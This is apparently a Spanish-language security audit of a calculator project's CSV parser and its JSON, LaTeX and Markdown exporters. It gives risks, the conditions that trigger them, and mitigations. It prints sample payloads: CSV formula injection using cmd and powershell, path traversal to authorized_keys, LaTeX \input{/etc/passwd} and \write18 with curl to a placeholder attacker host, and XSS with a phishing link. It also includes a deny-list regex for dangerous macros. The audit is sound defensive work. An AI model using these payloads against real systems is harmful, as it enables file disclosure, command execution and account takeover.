# Auditoría de Seguridad: Parser CSV y Exportadores (`src/chuspacalc/io/`)

- **Issue relacionado:** #2373
- **Alcance:** `src/chuspacalc/io/` (Parser CSV, Exportador JSON, Exportador LaTeX, Exportador Markdown y Plantillas de Exportación)
- **Objetivo:** Identificar vectores de inyección, *path traversal* y denegación de servicio (DoS) en el procesamiento de texto y rutas de archivo, precisando sus condiciones de materialización y mitigaciones sin alterar la funcionalidad base.

---

## 1. Resumen de Hallazgos por Archivo

| Módulo | Riesgo Principal | Severidad | Vector |
| :--- | :--- | :---: | :--- |
| **Parser CSV** (`parse_csv`) | CSV Formula Injection y DoS por tamaño de archivo sin límite | Alta | Celdas con `=`, `+`, `-`, `@` y archivos gigantes en memoria |
| **Exportador JSON** (`exportar_resultado`, `exportar_lista`) | *Path Traversal* y creación arbitraria de directorios | Alta | Rutas relativas con `../` o rutas absolutas del sistema en `ruta_archivo` |
| **Exportador LaTeX** (`escapar_latex`, `exportar_tabla`) | Inyección de comandos LaTeX y ejecución arbitraria | Crítica | Falta de escape para `\`, `{`, `}` y parámetro `formula` sin sanitizar |
| **Exportador Markdown** (`exportar_markdown`, `exportar_codigo`) | Ruptura de bloques de código e inyección HTML/Markdown | Media | Secuencias ```` ``` ```` en `resultado`/`codigo` y enlaces/HTML malicioso en `titulo` |
| **Plantillas** (`PlantillaExportacion`) | Falta de validación de longitud y caracteres de control en `campos` | Baja | Nombres de campos con secuencias de escape, saltos de línea o payload de inyección |

---

## 2. Análisis Detallado de Riesgos, Condiciones de Materialización y Mitigaciones

### 2.1. Parser CSV (`parse_csv`, `_leer_csv`)

#### Riesgos Identificados
1. **Inyección de Fórmulas CSV (CSV Injection / DDE):** El parser devuelve los valores crudos tal como aparecen en el archivo, sin neutralizar caracteres de inicio de fórmula (`=`, `+`, `-`, `@`, `\t`, `\r`).
2. **Denegación de Servicio (DoS) por tamaño de archivo y memoria:** `open(ruta, ...)` y `list(reader)` cargan todo el contenido en RAM sin verificar el tamaño del archivo ni el límite de campo (`csv.field_size_limit`). Además, el *fallback* silencioso a `latin-1` ante un `UnicodeDecodeError` procesa archivos binarios malformados.
3. **Path Traversal en lectura:** `file_path` acepta cualquier ruta accesible por el proceso sin validar si pertenece a un directorio permitido o si apunta a un enlace simbólico (*symlink*).

#### Condiciones de Materialización
- **CSV Injection:** Se materializa cuando un archivo CSV provisto por un usuario no confiable es procesado por `parse_csv` y sus valores se reexportan o abren posteriormente en software de hojas de cálculo (Microsoft Excel, LibreOffice Calc, Google Sheets) con ejecución de macros o fórmulas activas.
- **DoS por memoria:** Ocurre cuando la aplicación recibe un archivo CSV de gran volumen (cientos de MB o GB) o una línea única extremadamente larga sin validación previa en la capa de interfaz o API.
- **Path Traversal:** Se concreta si `file_path` proviene de una entrada controlada por el usuario (por ejemplo, un parámetro de consulta o formulario) sin restringirse a un directorio de trabajo autorizado, permitiendo leer archivos locales legibles por el proceso.

#### Ejemplo de Entrada Adversa
```csv
nombre,valor
"Juan","=cmd|' /C calc'!A0"
"Ana","@SUM(1+1)*cmd|' /C powershell IEX(...)'!A0"
```

#### Mitigación Recomendada
- **Validar tamaño antes de leer:** Verificar `os.path.getsize(ruta) <= MAX_CSV_BYTES` (ej. `5 * 1024 * 1024` para 5 MB) y configurar `csv.field_size_limit(1024 * 1024)`.
- **Sanitizar fórmulas:** Prefijar con una comilla simple (`'`) cualquier cadena destinada a exportación tabular que comience con `("=", "+", "-", "@", "\t", "\r")`.
- **Restringir directorio base:** Resolver la ruta real con `Path(ruta).resolve()` y comprobar que pertenezca al directorio permitido con `ruta_resuelta.is_relative_to(directorio_base)`.

---

### 2.2. Exportador JSON (`exportar_resultado`, `exportar_lista`, `_escribir_json`)

#### Riesgos Identificados
1. **Path Traversal y Escritura Arbitraria:** `_validar_ruta` únicamente verifica que `ruta_archivo` sea un `str` no vacío, permitiendo secuencias `../` o rutas absolutas.
2. **Creación no controlada de directorios:** `_escribir_json` ejecuta `os.makedirs(directorio, exist_ok=True)` sobre cualquier ruta proporcionada.
3. **DoS por serialización profunda:** `json.dumps(datos, indent=2)` puede agotar memoria o CPU con estructuras masivas o profundamente anidadas.

#### Condiciones de Materialización
- **Sobrescritura arbitraria:** Se materializa cuando `ruta_archivo` puede ser manipulada por el usuario (ej. desde CLI, API o archivo de configuración externo) **y** la función se invoca con `sobreescribir=True` con permisos de escritura sobre rutas fuera del directorio de salida esperado.
- **Creación de directorios no deseados:** Ocurre incluso con `sobreescribir=False` si el usuario especifica una ruta inexistente fuera del espacio de trabajo donde el proceso tenga permisos de creación de carpetas.
- **DoS:** Se activa si `datos` proviene de una fuente no acotada antes de llegar al exportador.

#### Ejemplo de Entrada Adversa
```python
exportar_resultado(
    resultado={"status": "ok"},
    ruta_archivo="../../../.ssh/authorized_keys",
    sobreescribir=True,
)
```

#### Mitigación Recomendada
- **Canonicidad de ruta:** Resolver enlaces simbólicos (`os.path.realpath`) y validar que la ruta destino resida dentro del directorio de exportación autorizado.
- **Validación de extensión:** Exigir que la ruta termine en `.json` (`os.path.splitext(ruta)[1].lower() == ".json"`).
- **Rechazar enlaces simbólicos:** Verificar `not os.path.islink(ruta_archivo)` antes de abrir el archivo para escritura.

---

### 2.3. Exportador LaTeX (`escapar_latex`, `exportar_tabla`)

#### Riesgos Identificados
1. **Escape incompleto en `escapar_latex`:** `_REEMPLAZOS_LATEX` escapa `&`, `%`, `$`, `#` y `_`, pero omite `\`, `{`, `}`, `~` y `^`, permitiendo inyectar comandos LaTeX a través de claves o valores de `parametros`.
2. **Ejecución remota de código (RCE) y lectura de archivos vía `formula`:** `exportar_tabla` inserta `formula` directamente dentro de `\[ ... \]` sin sanitización ni lista blanca.

#### Condiciones de Materialización
- **Lectura de archivos locales (`\input` / `\include`):** Se materializa en cualquier compilación estándar de LaTeX (`pdflatex`, `xelatex`, `lualatex`) cuando el archivo `.tex` generado con entradas no confiables en `parametros` o `formula` es compilado en un servidor o entorno local, exponiendo archivos legibles por el compilador dentro del PDF resultante.
- **Ejecución de comandos del sistema (`\write18`):** Se materializa específicamente cuando el documento `.tex` generado se compila con el flag `--shell-escape` (o `--enable-write18`) habilitado en el motor TeX, o mediante comandos permitidos en `shell_escape_commands`.

#### Ejemplo de Entrada Adversa
```python
# Inyección vía parámetros (la barra invertida no se escapa):
exportar_tabla(
    parametros={r"\input{/etc/passwd}": "10"},
    resultado=20,
)

# Inyección vía parámetro formula:
exportar_tabla(
    parametros={"x": 5},
    resultado=25,
    formula=r"x^2 \immediate\write18{curl http://atacante.tld}",
)
```

#### Mitigación Recomendada
- **Completar `_REEMPLAZOS_LATEX`:** Escapar primero `\` por `\textbackslash{}` (antes de introducir nuevas barras invertidas), además de `{` (`\{`), `}` (`\}`), `~` (`\textasciitilde{}`) y `^` (`\textasciicircum{}`).
- **Bloquear primitivas peligrosas en `formula`:** Aplicar una expresión regular de rechazo sobre `formula` para bloquear macros de I/O y ejecución como `\\(write18|input|include|openin|openout|read|catcode|def|newcommand|usepackage|verbatiminput)\b`.

---

### 2.4. Exportador Markdown (`exportar_markdown`, `exportar_tabla`, `exportar_codigo`, `exportar_lista`)

#### Riesgos Identificados
1. **Ruptura de bloques de código (*Fence Breakout*):** En `exportar_markdown` y `exportar_codigo`, el contenido se envuelve directamente entre triples acentos graves (```` ``` ````) sin verificar si el texto contiene esa misma secuencia.
2. **Inyección de HTML / XSS / Phishing:** Ninguna función sanitiza etiquetas HTML crudas (`<script>`, `<img onerror=...>`) ni enlaces con esquemas peligrosos (`javascript:`) en `titulo`, `descripcion`, `elementos` o celdas.
3. **Inyección de estructura Markdown:** `titulo` y `elementos` en `exportar_lista` no filtran saltos de línea (`\n`, `\r`), permitiendo inyectar nuevos encabezados o enlaces falsos.

#### Condiciones de Materialización
- **XSS almacenado o reflejado:** Se materializa cuando el archivo o cadena Markdown generado a partir de entradas de usuario se renderiza en un visor web (frontend, portal de reportes, navegador) que permite HTML embebido o no aplica un sanitizador estricto como DOMPurify tras convertir Markdown a HTML.
- **Suplantación de contenido (*Phishing* / Ruptura visual):** Ocurre en cualquier visor compatible con CommonMark/GFM cuando un usuario introduce ```` ``` ```` o saltos de línea en campos de texto libre, alterando la estructura del documento compartido.

#### Ejemplo de Entrada Adversa
```python
exportar_codigo(
    titulo="Resultado",
    codigo="x = 1\n```\n<script>alert('XSS')</script>\n[Descargar actualización](https://sitio-malicioso.tld)\n```python",
)
```

#### Mitigación Recomendada
- **Delimitadores dinámicos o escape de *backticks*:** Utilizar un delimitador con más acentos graves que cualquier secuencia consecutiva presente en el texto (ej. ```` ```` ```` si el texto contiene ```` ``` ````).
- **Delimitadores dinámicos o escape de *backticks*:** Utilizar un delimitador con más acentos graves que cualquier secuencia consecutiva presente en el texto (ej. ```` ```` ```` si el texto contiene ```` ``` ````).
- **Sanitización de texto en línea:** Eliminar saltos de línea y caracteres de control en `titulo`, `descripcion` y `elementos`, y escapar `<` y `>` (`&lt;`, `&gt;`) cuando el destino sea renderizado web.

---

### 2.5. Plantillas de Exportación (`PlantillaExportacion`)

#### Riesgos Identificados
1. **Deserialización sin límites en `PlantillaExportacion.cargar`:** No limita la cantidad máxima de elementos en `campos` ni la longitud de cada cadena.
2. **Propagación de payloads de inyección en `campos`:** `self.campos` admite cualquier `str`, incluyendo caracteres de control (`\n`, `\r`), barras invertidas (`\`) o prefijos de fórmula (`=`).

#### Condiciones de Materialización
- **Inyección de segundo orden:** Se materializa cuando una plantilla cargada desde una fuente externa (por ejemplo, un JSON importado por el usuario) contiene nombres de campos maliciosos y posteriormente se utiliza para filtrar o nombrar columnas/claves en los exportadores CSV, LaTeX o Markdown.
- **Consumo excesivo de memoria:** Ocurre si se carga un diccionario JSON manipulado con decenas de miles de entradas en `campos`.

#### Ejemplo de Entrada Adversa
```python
plantilla = PlantillaExportacion.cargar({
    "formato": "latex",
    "incluir_pasos": True,
    "campos": [r"\input{/etc/shadow}", "=HYPERLINK(\"http://evil.tld\")"],
})
```

#### Mitigación Recomendada
- **Restringir patrón de nombres de campos:** Validar cada elemento de `campos` contra una lista blanca de caracteres seguros (`^[a-zA-Z0-9_\-áéíóúÁÉÍÓÚñÑ ]{1,64}$`).
- **Limitar cardinalidad:** Establecer un límite máximo de campos por plantilla (ej. `len(campos) <= 100`).

---

## 3. Checklist de Seguridad para Nuevos Exportadores

Todo nuevo exportador o parser que se incorpore a `src/chuspacalc/io/` debe cumplir con los siguientes controles antes de su integración:

- [ ] **Validación de rutas de entrada/salida (*Path Traversal*):**
  - [ ] La ruta se normaliza y resuelve (`Path.resolve()` / `os.path.realpath()`) verificando que permanezca dentro del directorio base permitido.
  - [ ] Se rechazan explícitamente rutas con componentes `..`, bytes nulos (`\0`) y enlaces simbólicos (`os.path.islink()`).
  - [ ] Se valida que la extensión del archivo corresponda al formato esperado.
- [ ] **Límites de recursos (Prevención de DoS):**
  - [ ] Los archivos de lectura verifican un tamaño máximo en bytes antes de cargarse en memoria.
  - [ ] Las colecciones, tablas y cadenas de entrada tienen límites máximos definidos de longitud y profundidad.
- [ ] **Escapado específico del contexto de salida:**
  - [ ] **CSV:** Celdas que inician con `=`, `+`, `-`, `@`, `\t` o `\r` se neutralizan para evitar *Formula Injection*.
  - [ ] **LaTeX:** Se escapan todos los caracteres reservados (`\`, `{`, `}`, `&`, `%`, `$`, `#`, `_`, `~`, `^`) y se bloquean macros de I/O o ejecución (`\write18`, `\input`, `\include`, `\openout`).
  - [ ] **Markdown / HTML:** Se neutralizan cierres prematuros de bloques (```` ``` ````), etiquetas HTML crudas (`<`, `>`) y esquemas de URL peligrosos (`javascript:`, `data:`).
  - [ ] **JSON / XML / YAML:** Se utilizan serializadores estándar seguros (prohibido `yaml.load` sin `SafeLoader` o construcción manual de strings por concatenación).
- [ ] **Manejo seguro de errores:**
  - [ ] Los mensajes de excepción (`ErrorValidacion`) no exponen rutas absolutas internas del servidor ni volcados de datos sensibles.
- [ ] **Pruebas adversas automatizadas:**
  - [ ] Existen pruebas unitarias con entradas maliciosas (rutas `../../`, payloads `\write18`, fórmulas `=cmd|...` y archivos vacíos o sobredimensionados).